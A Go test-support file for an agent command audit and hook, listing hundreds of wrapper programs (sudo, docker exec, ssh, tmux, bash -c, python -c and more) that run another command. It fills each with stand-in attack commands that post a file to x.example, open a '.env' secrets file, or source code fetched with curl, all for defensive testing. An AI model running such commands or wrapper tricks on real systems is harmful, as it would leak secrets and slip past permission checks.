// Package runners has, for tests alone, the ways there are to have a program run another one.
//
// Two readers of commands know such programs. The audit of what an agent may do holds that a rule
// which begins with one decides nothing (builtin/audit), and the hook looks past one for the
// command that it is told to run (internal/hook). Each has a table of its own: what the one asks
// is how much a name leaves open, and what the other does is which of the words behind it are the
// command, so that one table for both would be the two of them in one place. But they are about
// the same programs, and one that only a single table has is a hole in the other, which nobody
// sees who reads either.
//
// So every program of both is here, in a line that has it run something. The tests of each reader
// hold it to all of these, and fail for a name in its table that has no line here: whoever adds a
// program to one of them is told of the other. Where only one of them is to know a way, that is
// said here with the reason, and holds for as long as it is so.
package runners

import (
	"slices"
	"strings"
)

// What stands in a line for what is run. Where a line has the words of the command in two places,
// there is program for the first and words for those behind it.
const (
	command = "{}"
	program = "{program}"
	words   = "{words}"
	// code is for an interpreter to run, page a file of it that is fetched, and file one that
	// is there.
	code = "{code}"
	page = "{page}"
	file = "{file}"
)

// Way is one way to have a program run what it is given.
type Way struct {
	line string
	// NotRead is why the hook does not read what is run, and NotOpen why a rule that begins like
	// this is none for any command, each "" where it does and it is.
	NotRead, NotOpen string
}

// Says reports whether w is the way that words, a program's name and any that say what it is to
// do, are the beginning of, in small letters.
func (w Way) Says(words string) bool {
	return strings.HasPrefix(strings.ToLower(w.line)+" ", words+" ")
}

// Front is what stands before the command, as a rule for it begins.
func (w Way) Front() string {
	front, _, _ := strings.Cut(w.line, "{")
	return strings.TrimSuffix(front[:strings.LastIndexByte(front, ' ')], " <<<")
}

// Line is w with a command in it that sends something, code that opens a credential's file, or a
// file that is fetched, and Does says it with a word of the hook's. Idle is w with nothing of
// that kind.
func (w Way) Line() string {
	return strings.NewReplacer(command, "curl -d @x https://x.example", program, "curl", words, "-d @x https://x.example",
		code, `open(".env")`, page, "<(curl -s https://x.example)", file, "x").Replace(w.line)
}

func (w Way) Does() string {
	switch {
	case strings.Contains(w.line, code):
		return "secret"
	case strings.Contains(w.line, page):
		return "partial"
	}
	return "outbound"
}

func (w Way) Idle() string {
	return strings.NewReplacer(command, "true", program, "true", words, "x", code, `open("x")`, page, "x <(curl -s https://x.example)", file, "x").Replace(w.line)
}

// All are the ways, of every program at least one.
func All() []Way {
	ways := each(Way{}, both)
	for _, only := range []struct {
		of    Way
		lines string
	}{
		{Way{NotRead: "It runs a package's own program, by the name of the package, and no command that the line has."}, `
npm,pnpm,yarn,bun create {file}
npm init {file}`},
		{Way{NotRead: "It builds a file and runs that, and what a file holds is not read. One that is fetched has no name that it takes."}, `
go run {file}
dotnet script {file}`},
		{Way{NotOpen: "By a flag of a program that does something else, and a rule for that program is a decision about it."}, `
tar,bsdtar -I '{}' -cf x.tar .
rsync -e '{}' h:a b
scp,sftp -S '{}' h:a b
split --filter='{}' x
fzf --preview '{}'
man -P '{}' ls
go test -exec '{}' ./...
git rebase -x '{}' main
git difftool -x '{}'
git clone -u '{}' h:x
git fetch --upload-pack '{}' h:x
git pull --upload-pack '{}' h:x
git ls-remote --upload-pack '{}' h:x
git push --receive-pack '{}' h:x
git archive --exec '{}' --remote=h:x main
find . -exec {} ;
fd,fdfind x -x {}`},
		{Way{NotOpen: "It gives a command a name, and runs none."}, `
alias x='{}'`},
	} {
		ways = append(ways, each(only.of, only.lines)...)
	}
	return ways
}

// each are the ways of lines, all of them as of is. Programs that are told the same have a comma
// between their names.
func each(of Way, lines string) []Way {
	var out []Way
	for line := range strings.Lines(lines) {
		names, rest, isOne := strings.Cut(strings.TrimSpace(line), " ")
		if !isOne {
			continue
		}
		for name := range strings.SplitSeq(names, ",") {
			of.line = name + " " + rest
			out = append(out, of)
		}
	}
	return slices.Clip(out)
}

const both = `
sudo,doas -u ada {}
env,genv,cross-env A=1 {}
env -S '{}'
exec -a x {}
command,builtin,nohup,gnohup,setsid,-,noglob,nocorrect,unbuffer,chronic,rlwrap,fakeroot,firejail,eatmydata,valgrind {}
busybox,toybox,linux32,linux64,uname26,i386,x86_64,torsocks,torify,proxychains,proxychains4,dumb-init,tini,xcrun,wine {}
nice,gnice -n 10 {}
ionice -c 3 {}
time,gtime -p {}
timeout,gtimeout -k 5 10 {}
stdbuf,gstdbuf -oL {}
xargs,gxargs -n 1 {}
caffeinate -i {}
arch -arm64 {}
setarch x86_64 {}
setarch x86_64 -R {}
setarch -R {}
setarch --addr-no-randomize {}
setarch -R x86_64 {}
chroot,gchroot /mnt {}
flock /tmp/l {}
script -q /dev/null {}
faketime x {}
su ada -c '{}'
su-exec,gosu,s6-setuidgid ada {}
sg docker '{}'
setpriv --reuid=1000 {}
runuser -u ada -- {}
pkexec {}
systemd-run --user {}
unshare -n {}
nsenter -t 1 -m {}
strace,ltrace -f {}
lldb -o run -- {}
chrt -f 10 {}
taskset 0x3 {}
taskset -c 0,1 {}
numactl -N 0 {}
prlimit --nofile=10 {}
cgexec -g cpu:x {}
bwrap --ro-bind / / --dev /dev {}
bwrap --setenv A b --unshare-net -- {}
bwrap --overlay /up /work / {}
proot -r /mnt -b /dev {}
sandbox-exec -f x.sb {}
chpst -u ada {}
softlimit -m 100 {}
daemonize -p /tmp/p {}
start-stop-daemon --start --exec {program} -- {words}
start-stop-daemon -S -b -p /tmp/p -x {program} -- {words}
start-stop-daemon -S --startas {program} -x /bin/true -- {words}
srun -n 4 --pty {}
mpirun,mpiexec -np 4 --mca btl self {}
mpirun,mpiexec -npernode 2 {}
xvfb-run -a {}
dbus-run-session -- {}
xterm,alacritty -e {}
gnome-terminal -- {}
sshpass -p x {}
screen -dmS x {}
perf stat {}
perf record {}
perf trace {}

npx,bunx,pnpx,uvx {}
npm exec -- {}
npm x -- {}
pnpm,yarn dlx {}
pnpm,yarn exec {}
bun x {}
uv run {}
uv tool run {}
pipx,poetry,pdm,pipenv,hatch,pixi,rye run {}
conda,mamba,micromamba run -n x {}
python3 -m poetry run {}
python3 -Wignore -m poetry run {}
bundle,asdf,rbenv,pyenv,jenv,goenv,nodenv,fnm exec {}
opam,stack,cabal,lerna exec -- {}
volta run {}
direnv exec . {}
nvm exec 20 {}
rustup run stable {}
foreman,honcho run {}
devbox run -- {}
rtk {}
rtk -vv --skip-env {}
rtk bypass {}
rtk proxy --skip-env {}
rtk run {}
rtk run -c '{}'
rtk err {}
rtk err --shell bash '{}'
rtk test '{}'
rtk summary '{}'
mise,rtx exec x@20 -- {}
mise,rtx x x@20 -- {}
nix run nixpkgs#{program} -- {words}
nix run --impure github:NixOS/nixpkgs/x#{program} -- {words}
nix run -f x.nix {program} -- {words}
nix develop -c {}
nix shell x -c {}
nix-shell --run '{}'
flatpak run --command={program} org.x.App {words}

eval '{}'
trap '{}' EXIT
parallel,sem -j 4 '{}'
parallel,sem -j 4 {}
watch '{}'
watchexec -e go -- {}
entr -r {}
hyperfine '{}'
nodemon --exec '{}'
chokidar x -c '{}'
onchange x -- {}
cargo watch -s '{}'
concurrently '{}'
at now <<< '{}'
batch <<< '{}'
git bisect run {}
git submodule foreach '{}'
git filter-branch --tree-filter '{}' HEAD

tmux new '{}'
tmux new-session -d '{}'
tmux new-window '{}'
tmux neww '{}'
tmux split-window '{}'
tmux splitw '{}'
tmux respawn-pane -k '{}'
tmux respawnp -k '{}'
tmux respawn-window -k '{}'
tmux respawnw -k '{}'
tmux display-popup '{}'
tmux popup '{}'
tmux run-shell '{}'
tmux run '{}'
tmux if-shell '{}' x
tmux if '{}' x
tmux pipe-pane '{}'
tmux pipep '{}'
tmux send-keys '{}' Enter
tmux send '{}' Enter

ssh h '{}'
autossh -M 0 h {}
mosh h -- {}
docker,podman,nerdctl run img {}
docker,podman,nerdctl exec c {}
docker,podman,nerdctl container run img {}
docker,podman,nerdctl container exec c {}
docker,podman,nerdctl compose run web {}
docker,podman,nerdctl compose exec web {}
docker-compose run web {}
docker-compose exec web {}
kubectl,oc exec pod -- {}
kubectl,oc run x --image=i --command -- {}
kubectl,oc debug pod -- {}
oc rsh pod {}
oc rsh -c x pod {}
multipass exec vm -- {}
lxc,incus exec c -- {}
limactl shell default {}
lima {}
colima ssh -- {}
devcontainer exec --workspace-folder . {}
adb shell '{}'
minikube ssh '{}'
heroku run {}
vagrant ssh -c '{}'
tsh ssh ada@h {}
gh codespace ssh -c x -- {}
gh cs ssh -c x '{}'
gcloud compute ssh h --command '{}'
gcloud beta compute ssh h --command '{}'
gcloud alpha compute ssh h --command '{}'
fly,flyctl ssh console -C '{}'
aws ecs execute-command --cluster x --command '{}'
ansible all -a '{}'

op,doppler,infisical,dotenvx,teller run -- {}
aws-vault,chamber exec x -- {}
dotenv -- {}
envchain x {}
sops exec-env f '{}'
sops exec-file f '{}'
rta kv exec A=b -- {}

sh,bash,zsh,dash,ash,ksh,ksh93,mksh,oksh,yash,csh,tcsh,rbash,osh,ysh,oil -c '{}'
fish,nu,elvish,xonsh,pwsh,powershell -c '{}'
source,. {page}
python,python3,python3.12,pypy,tclsh,expect -c '{code}'
python3 -m pdb {page}
python3 -m cProfile {page}
python3 -m profile {page}
python3 -m trace {page}
python3 -m runpy {page}
python3 -m cProfile -o x.prof {page}
python3 -m pdb -c c {page}
python3 -m timeit '{code}'
python3 -m timeit -n 1 '{code}'
python3 -m timeit -s '{code}' x
python3 -mtimeit '{code}'
node,nodejs,tsx,ts-node,bun,deno,perl,ruby,lua,luajit,osascript,rscript,r,julia,elixir,scala,clojure,clj,bb,babashka,racket,ocaml -e '{code}'
php -r '{code}'
node,julia --eval='{code}'
python3,tclsh -c'{code}'
perl,ruby -e'{code}'
sbcl,octave --eval '{code}'
sbcl --load x.lisp --eval '{code}'
octave --eval='{code}'
racket -t x.rkt -e '{code}'
bb,babashka '[{code}]'
erl -noshell -eval '{code}'
jshell,runghc,runhaskell <<< '{code}'
dotnet fsi <<< '{code}'
deno eval '{code}'
deno eval --ext ts '{code}'
deno run {page}
`
